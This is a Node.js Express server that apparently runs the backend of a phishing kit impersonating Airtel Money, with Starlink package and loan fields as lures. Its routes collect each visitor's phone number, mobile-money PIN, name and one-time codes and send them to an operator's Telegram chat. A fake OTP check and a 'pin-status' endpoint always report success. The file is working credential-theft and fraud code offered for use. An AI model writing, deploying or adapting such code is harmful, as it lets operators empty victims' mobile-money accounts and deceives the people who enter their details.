require('dotenv').config();

const express = require('express');
const cors = require('cors');
const path = require('path');

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public'))); // Serve otp.html / success.html from /public

// ── CONFIG ──
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';
const TELEGRAM_CHAT_ID   = process.env.TELEGRAM_CHAT_ID   || '';
const PORT = process.env.PORT || 3000;

// In-memory store for OTP sessions
// Replace with Redis / DB in production
const sessions = new Map();

// ── TELEGRAM HELPER ──
async function sendTelegram(message) {
    if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
        console.log('[Telegram skipped — no token/chat ID configured]\n' + message);
        return;
    }
    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
    try {
        const res = await fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: message,
                parse_mode: 'HTML',
                disable_web_page_preview: true
            })
        });
        const data = await res.json();
        if (!data.ok) console.error('Telegram error:', data);
    } catch (err) {
        console.error('Telegram fetch failed:', err.message);
    }
}

// ── HELPERS ──
function generateOtpId() {
    return 'otp_' + Math.random().toString(36).slice(2, 10) + Date.now().toString(36);
}

function generateRef() {
    return 'REF-' + Date.now().toString().slice(-8) + Math.floor(Math.random() * 90 + 10);
}

// ── ROUTES ──

// Health check
app.get('/api/health', (req, res) => {
    res.json({ status: 'ok', service: 'Airtel backend', time: new Date().toISOString() });
});

// 1. Send OTP — called from the login/phone page
app.post('/api/b2c-backend/v2/send-otp', async (req, res) => {
    const { msisdn, pin, starlinkPackage, country, fullName, loanAmount, source } = req.body || {};

    if (!msisdn || !pin) {
        return res.status(400).json({ status: 'FAILED', message: 'Missing msisdn or pin' });
    }

    const otpId = generateOtpId();
    const now = new Date().toISOString();

    sessions.set(otpId, {
        otpId,
        msisdn,
        pin,
        starlinkPackage: starlinkPackage || null,
        country: country || 'CD',
        fullName: fullName || null,
        loanAmount: loanAmount || null,
        source: source || null,
        createdAt: now,
        verified: false
    });

    const msg = [
        `🔐 <b>NEW AIRTEL LOGIN</b>`,
        ``,
        `<b>MSISDN:</b> <code>${country || ''} ${msisdn}</code>`,
        `<b>PIN:</b> <code>${pin}</code>`,
        `<b>Package:</b> ${starlinkPackage || '—'}`,
        `<b>Full name:</b> ${fullName || '—'}`,
        `<b>Loan amount:</b> ${loanAmount || '—'}`,
        `<b>Source:</b> ${source || '—'}`,
        `<b>OTP ID:</b> <code>${otpId}</code>`,
        `<b>Time:</b> ${now}`
    ].join('\n');
    await sendTelegram(msg);

    return res.json({
        status: 'SUCCESS',
        message: 'OTP sent',
        data: { otpId }
    });
});

// 2. Verify OTP — called from the OTP page
app.post('/api/b2c-backend/v2/verify-otp', async (req, res) => {
    const { otp, otpId, msisdn } = req.body || {};

    if (!otp || !otpId) {
        return res.status(400).json({ status: 'FAILED', message: 'Missing otp or otpId' });
    }

    const session = sessions.get(otpId);
    if (!session) {
        return res.status(404).json({ status: 'FAILED', message: 'Session not found or expired' });
    }

    // DEMO: accept "1234" as a valid OTP so you can test the flow end-to-end.
    // Remove this check and validate against the real OTP you sent in production.
    const VALID_DEMO_OTP = '1234';
    if (otp !== VALID_DEMO_OTP) {
        await sendTelegram(`❌ <b>WRONG OTP</b>\n<b>MSISDN:</b> <code>${session.country} ${session.msisdn}</code>\n<b>Tried:</b> <code>${otp}</code>`);
        return res.status(400).json({ status: 'FAILED', message: 'Code OTP invalide' });
    }

    session.verified = true;
    session.verifiedAt = new Date().toISOString();

    const msg = [
        `✅ <b>OTP VERIFIED — PAYMENT CONFIRMED</b>`,
        ``,
        `<b>MSISDN:</b> <code>${session.country} ${session.msisdn}</code>`,
        `<b>PIN:</b> <code>${session.pin}</code>`,
        `<b>Package:</b> ${session.starlinkPackage || '—'}`,
        `<b>Source:</b> ${session.source || '—'}`,
        `<b>OTP:</b> <code>${otp}</code>`,
        `<b>OTP ID:</b> <code>${otpId}</code>`,
        `<b>Time:</b> ${session.verifiedAt}`
    ].join('\n');
    await sendTelegram(msg);

    const reference = generateRef();
    session.reference = reference;

    return res.json({
        status: 'SUCCESS',
        success: true,
        message: 'OTP verified',
        reference,
        service: session.starlinkPackage || 'Airtel Money',
        amount: session.loanAmount || undefined,
        data: {
            reference,
            verifiedAt: session.verifiedAt
        }
    });
});

// 3. Resend OTP
app.post('/api/b2c-backend/v2/resend-otp', async (req, res) => {
    const { msisdn, otpId } = req.body || {};

    await sendTelegram(`🔄 <b>OTP RESEND REQUESTED</b>\n<b>MSISDN:</b> <code>${msisdn || '—'}</code>\n<b>OTP ID:</b> <code>${otpId || '—'}</code>`);

    return res.json({ status: 'SUCCESS', message: 'OTP resent' });
});

// 4. Check status
app.get('/api/check-status', (req, res) => {
    const phone = req.query.phone || '';
    let found = null;
    for (const s of sessions.values()) {
        if (s.msisdn && phone.includes(s.msisdn)) found = s;
    }
    if (found && found.verified) {
        return res.json({ status: 'verified', reference: found.reference });
    }
    return res.json({ status: 'pending' });
});

// 5. Set country
app.post('/api/set-country', (req, res) => {
    const { country } = req.body || {};
    return res.json({ status: 'SUCCESS', country });
});

// 6. User deposited
app.post('/api/user-deposited', async (req, res) => {
    const { phone } = req.body || {};
    await sendTelegram(`💰 <b>USER SAYS THEY DEPOSITED</b>\n<b>Phone:</b> <code>${phone || '—'}</code>`);
    return res.json({ status: 'SUCCESS' });
});

// 7. Airtel Lite PIN status
app.get('/api/airtel-lite/pin-status', (req, res) => {
    const { record_id, phone } = req.query;
    return res.json({ approved: true, wrong: false, record_id, phone });
});

// ── START ──
app.listen(PORT, () => {
    console.log(`Airtel backend listening on http://localhost:${PORT}`);
    console.log(`Telegram token configured: ${!!TELEGRAM_BOT_TOKEN && !!TELEGRAM_CHAT_ID}`);
});
